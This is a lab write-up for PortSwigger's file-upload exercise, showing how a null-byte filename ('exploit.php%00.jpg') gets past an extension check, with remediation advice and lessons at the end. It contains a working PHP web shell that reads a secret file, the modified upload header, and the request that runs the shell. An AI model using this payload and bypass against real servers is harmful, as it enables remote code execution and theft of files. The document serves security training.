---
title: "PortSwigger Lab — Web Shell Upload via Obfuscated File Extension"
date: 2026-12-15
tags:
  - writeup
  - portswigger
  - file-upload
  - remote-code-execution
  - web-shell
  - null-byte-injection
draft: false
---

> [!summary] Executive Summary
> This lab restricts uploads to JPG and PNG files by inspecting the filename's extension — a direct upload of `exploit.php` is correctly rejected. The underlying flaw is a classic **null byte injection**: the validation logic checks that the filename *contains* an allowed extension, while the filesystem layer that actually stores the file treats a URL-decoded null byte (`%00`) as a string terminator. Submitting a filename of `exploit.php%00.jpg` satisfies the validator (which sees the trailing `.jpg`) while the file is actually written to disk as `exploit.php`, truncated at the null byte — completely bypassing the extension check without needing to disguise the file's content or MIME type at all.

## Reconnaissance & Enumeration

The lab description notes that certain extensions are blacklisted, but that the defense "can be bypassed using a classic obfuscation technique":

![[fileupload5-1-lab-overview.png]]

Attempting to upload a PHP web shell (`exploit.php`) containing:

```php
<?php echo file_get_contents('/home/carlos/secret'); ?>
```

...is rejected:

![[fileupload5-2-jpg-png-only-blocked.png]]

```
Sorry, only JPG & PNG files are allowed
Sorry, there was an error uploading your file.
```

This confirms the server checks the filename's extension before accepting the upload.

## Exploitation

The `POST /my-account/avatar` request was sent to Burp Repeater to manipulate the upload's `Content-Disposition` header directly. The `filename` field was changed to embed a URL-encoded null byte (`%00`) immediately after the `.php` extension, followed by an allowed extension:

```
Content-Disposition: form-data; name="avatar"; filename="exploit.php%00.jpg"
Content-Type: application/x-php
```

The reasoning behind this payload: the filename-extension validator reads the string and sees it ends in `.jpg`, satisfying the whitelist check. However, the underlying C-based filesystem APIs that the web server ultimately uses to write the file to disk treat a null byte as a string terminator — so the file is actually saved using only the portion of the filename up to and including `.php`, with everything after the null byte silently discarded.

The upload is accepted, and critically, the server's own confirmation message reveals the *actual* filename that was written to disk:

![[fileupload5-3-null-byte-filename-uploaded.png]]

```
The file avatars/exploit.php has been uploaded.
```

This confirms the hypothesis directly — despite submitting `exploit.php%00.jpg`, the stored file is `exploit.php`, with its full, unmodified PHP payload intact.

Requesting the file at its real stored name then triggers execution:

![[fileupload5-4-get-exploit-php-secret-leaked.png]]

```http
GET /files/avatars/exploit.php HTTP/2

HTTP/2 200 OK
...
9kj2BHCiSsXUNlervdUitkpBPynYIoOd
```

The secret is submitted through the lab's "Submit solution" dialog:

![[fileupload5-5-submit-solution-dialog.png]]

Confirming the lab as solved:

![[fileupload5-6-lab-solved.png]]

## Privilege Escalation

Not applicable — as with the earlier labs in this series, achieving arbitrary PHP execution on the server is itself the full compromise; reading `carlos`'s secret is simply the lab's proof-of-impact mechanism.

## Remediation

- **Perform extension validation on the filename as it will actually be used by the filesystem**, not on the raw, un-truncated client-supplied string. In practice this means validating the filename only after any null-byte handling, path normalization, and decoding has already taken place — ideally in the same language/runtime layer that will eventually write the file.
- **Use an allowlist of file extensions with an exact-match (or strict suffix-match) comparison**, rather than a check for the mere presence of an allowed substring anywhere in the filename.
- **Generate the stored filename server-side**, discarding the client-supplied name entirely except as display metadata — this removes the null-byte injection vector, along with the path traversal vector seen in [[3 - File Upload - Web Shell Upload via Path Traversal|Lab 3]], at the source.
- **Store uploaded files outside the web root, or in a location where script execution is explicitly disabled**, as recommended throughout this series — the single most effective defense regardless of how the filename or content-type check is ultimately bypassed.

## Lessons Learned

- Null byte injection is an old but still-relevant vulnerability class: it exploits the difference between a *higher-level language's* string representation (Python, PHP, Java strings can contain embedded nulls and are measured by explicit length) and the *C-level* filesystem APIs underneath most web servers and operating systems, which treat a null byte as "end of string." Any time a validation check happens in one layer and the consuming operation happens in another, a gap like this can exist.
- This is conceptually the same root cause pattern seen across this entire File Upload series: a validator inspects one representation of the data (the raw filename string, the declared `Content-Type`, the pre-decoded path) while a different component acts on another representation (the filesystem-truncated filename, the real file bytes, the decoded path). See also the decode-order mismatch in [[3 - File Upload - Web Shell Upload via Path Traversal|Lab 3]] and the equivalent SSRF-side double-encoding bypasses in [[3 - SSRF - SSRF with Blacklist-Based Input Filter|SSRF Lab 3]].
- Practically, whenever an extension-based filter is suspected, appending a URL-encoded null byte before the allowed extension (`%00.jpg`, `%00.png`) is a near-zero-cost test to run before assuming the filter only does simple suffix matching.
